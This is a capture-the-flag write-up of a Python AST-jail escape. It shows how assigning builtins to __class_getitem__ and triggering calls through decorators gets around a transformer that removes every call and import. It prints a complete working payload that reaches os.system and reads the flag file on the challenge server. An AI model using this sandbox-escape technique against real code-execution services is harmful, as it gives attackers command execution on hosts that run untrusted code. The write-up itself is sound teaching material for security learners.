# Alphactf — "chouf w ma touchich" (Misc, 500 pts)

> "Always remember: chouf w ma touchich"
> — Moroccan Darija: *"Look, but don't touch."*

This is a Python AST jail. The challenge hands you a tiny Python service that
takes source code, rewrites it to remove every function call and every import,
and then runs it with empty builtins. The title is the hint: you can *look* at
the interpreter internals, but you're not supposed to be able to *touch* them.

The flag:

```
Alphactf{your_own_ast_betrayed_you}
```

---

## 1. First look

The tarball contained a single file:

```
misc_chouf-w-ma-touchich/
└── server.py   (1721 bytes)
```

Here is the whole service, abridged:

```python
import ast

class Neuter(ast.NodeTransformer):
    def visit(self, node):
        if isinstance(node, ast.Call):
            return self.zap_call(node)
        if isinstance(node, (ast.Import, ast.ImportFrom)):
            return self.zap_import(node)
        return self.generic_visit(node)

    def zap_call(self, node):
        self.generic_visit(node)
        return ast.copy_location(
            ast.Call(func=ast.Name(id="stub_call", ctx=ast.Load()),
                     args=[], keywords=[]),
            node,
        )

    def zap_import(self, node):
        self.generic_visit(node)
        return ast.copy_location(
            ast.Expr(value=ast.Call(
                func=ast.Name(id="stub_import", ctx=ast.Load()),
                args=[], keywords=[])),
            node,
        )

...
env = {"__builtins__": {}, "stub_call": stub_call, "stub_import": stub_import}
exec(compile(tree, "<payload>", "exec"), env)
```

So the rules are:

1. **Every `ast.Call` is replaced** by `stub_call()` (which just prints `nope.`).
2. **Every import statement is replaced** by `stub_import()` (which prints `no import.`).
3. The execution environment has `__builtins__ = {}`, `stub_call`, and `stub_import`.
4. Exceptions are caught and printed back as `error: Type: message`.

No `print(...)`, no `open(...)`, no `__import__(...)`. At first glance the only
things left are expressions: names, attributes, subscripts, literals, lambdas,
comprehensions, `for`/`while`/`if`, class/function definitions, decorators, etc.

The obvious door is gone. We need to find a door that is not an `ast.Call`.

---

## 2. The wall

The first instinct is to reach the real builtins through the two functions we
*do* have:

```python
stub_call.__globals__['__builtins__']
```

That is just attribute access and subscripting — both are allowed. So we can
**reference** any builtin, including `open`, `__import__`, and `os.system`, but
we cannot write `open("flag.txt")` because that call gets zapped.

Writing `X = open` works. Writing `X[...]` on the other hand is an
`ast.Subscript`, and subscripting is implemented by the interpreter calling
`__getitem__` / `__class_getitem__` in bytecode. The AST transformer never sees
those calls. That is our way in.

---

## 3. First attempt: `__class_getitem__ = open`

The idea: define a class whose `__class_getitem__` *is* `open`, then do
`X["flag.txt"]`. The subscript has no `ast.Call`, but at runtime it calls
`open("flag.txt")`.

```python
class X:
    __class_getitem__ = open

f = X["flag.txt"]
for line in f:
    assert 0, line
```

Locally this failed with:

```
error: NameError: __build_class__ not found
```

Of course. A `class` statement is desugared to a call to `__build_class__`, and
we're running with `__builtins__ = {}`. So even *defining* a class needs a
builtin we don't have.

This was the first real obstacle.

---

## 4. The subtlety: `__builtins__` is bound early

My next thought was to just set the builtins ourselves before defining the
class:

```python
__builtins__ = stub_call.__globals__['__builtins__']

class X:
    __class_getitem__ = open
```

But that doesn't work. The frame created by `exec()` captures its builtins
(`f_builtins`) **when the frame is created**, based on `__builtins__` in the
globals dict at that moment. Reassigning the global `__builtins__` mid-frame
does not update the frame that is already running. The class statement still
looks in the stale, empty builtins and still raises `NameError: __build_class__
not found`.

So we need the class statement to run inside a **new frame** created *after*
we've fixed up `__builtins__`.

---

## 5. Enter the decorator (a call that isn't an `ast.Call`)

How do we invoke a function without writing `(...)`?

A decorator. This:

```python
@builder
def dummy():
    pass
```

compiles to bytecode that creates `dummy` and then calls `builder(dummy)`.
There is no `ast.Call` node for the decorator application — the call is emitted
by the compiler. The transformer never touches it.

That gives us exactly what we need: a way to call a function we control, which
then gets a **fresh frame** with the corrected builtins.

```python
__builtins__ = stub_call.__globals__['__builtins__']

def builder(fn):
    class X:
        __class_getitem__ = open   # resolved with the real builtins now
    return X

@builder
def dummy():
    pass

f = dummy["flag.txt"]
for line in f:
    assert 0, line
```

Tested locally with a dummy flag, this worked:

```
error: AssertionError: FLAG{local_test_123}
```

We used `assert 0, line` to smuggle the file contents into an exception
message, because `print(...)` and `f.read()` are calls we can't write. The
server's exception handler prints the message for us.

So the primitive is:

* `__class_getitem__ = some_builtin_c_function`
* `Thing[arg]` → `some_builtin_c_function(arg)`

---

## 6. Getting a shell (and a lesson about descriptors)

Reading the flag with `open` was already enough, but `os.system` is nicer:
command output goes straight to the inherited stdout, i.e. the socket.

First get the `os` module. `__import__` is a C builtin, so it works through the
same subscript trick:

```python
def b_import(fn):
    class Y:
        __class_getitem__ = __import__
    return Y

@b_import
def z(): pass

os = z["os"]
```

Then:

```python
def b_sys(fn):
    class S:
        __class_getitem__ = os.system
    return S

@b_sys
def q(): pass

q["cat flag.txt"]
```

I first tried `os.popen` instead of `os.system`, and got:

```
error: TypeError: invalid cmd type (<class 'type'>, expected string)
```

Why? `os.popen` is a normal **Python** function, and Python functions are
descriptors. When stored as a class attribute, accessing it binds it to the
class, so `S[cmd]` actually called `os.popen(S, cmd)` — the class object was
passed as the command. `open`, `__import__`, and `os.system` are C-level
`builtin_function_or_method` objects, which are *not* descriptors, so they
receive only the subscript key. That's why `os.system` worked.

---

## 7. Connecting to the remote

The service is TLS. Two small operational hiccups:

* Plain `ncat` without `--no-shutdown` closed the connection right after stdin
  EOF, so we only saw the first `>>>` prompt and no result.
* A quick Python `ssl` client produced binary garbage (TLS record bytes), which
  was a client-side quirk — not worth fighting.

The reliable invocation was:

```bash
ncat -v --ssl --no-shutdown \
  misc-chouf-w-ma-touchich.challs.alphabit.club 9305 \
  < payload.py
```

`--no-shutdown` keeps the socket open after we finish sending, so the server
has time to execute and send output back.

---

## 8. Recon and flag

First command list (`id; pwd; ls -la; ls -la /; find ...`) showed:

* running as uid `10001`, in a temp dir like `/tmp/chouf.CoG918`;
* a per-session `flag.txt` (36 bytes) sitting in the current directory;
* lots of leftover `/tmp/chouf.*` dirs from other connections.

So no path hunting was needed — the flag was right there in `pwd`:

```python
q["cat flag.txt"]
```

Output:

```
Alphactf{your_own_ast_betrayed_you}
```

---

## 9. Clean exploit

```python
# 1. Reach the real builtins through a function's globals, and put them
#    where new frames will pick them up.
__builtins__ = stub_call.__globals__['__builtins__']

# 2. Helper: a class whose subscript calls __import__(key).
def b_import(fn):
    class Y:
        __class_getitem__ = __import__
    return Y

# 3. Invoke b_import via a decorator (a bytecode call, not an ast.Call),
#    so its class statement sees the real __build_class__.
@b_import
def z(): pass

os = z['os']

# 4. Same trick, but the subscript now runs os.system(key).
def b_sys(fn):
    class S:
        __class_getitem__ = os.system
    return S

@b_sys
def q(): pass

# 5. Touch nothing; just look.
q['cat flag.txt']
```

Save it as `payload.py`, terminate with a line containing only `EOF`, and send:

```bash
ncat --ssl --no-shutdown misc-chouf-w-ma-touchich.challs.alphabit.club 9305 < payload.py
```

---

## 10. Takeaways

* Blocking `ast.Call` only blocks **explicit** calls. Python is full of
  **implicit** calls: subscripting (`__getitem__` / `__class_getitem__`),
  iteration (`__iter__` / `__next__`), context managers (`__enter__` /
  `__exit__`), decorators, comparisons, class creation, etc.
* `__class_getitem__` is a beautiful escape hatch because it is triggered by
  `[]` and can be assigned an existing builtin directly.
* `exec(..., env)` binds the frame's builtins at frame creation. Assigning
  `env["__builtins__"]` later does not help the *current* frame, but it does
  affect *new* frames — which is why decorator-triggered functions are the key.
* C builtins vs Python functions matters: descriptors bind `self`/`cls`, plain
  `builtin_function_or_method` objects don't. That difference is why
  `os.system` worked and `os.popen` didn't.
* And the challenge title was right: the winning move was to look at how the
  interpreter does things, not to call anything ourselves.

*chouf w ma touchich — but the AST still betrayed itself.*
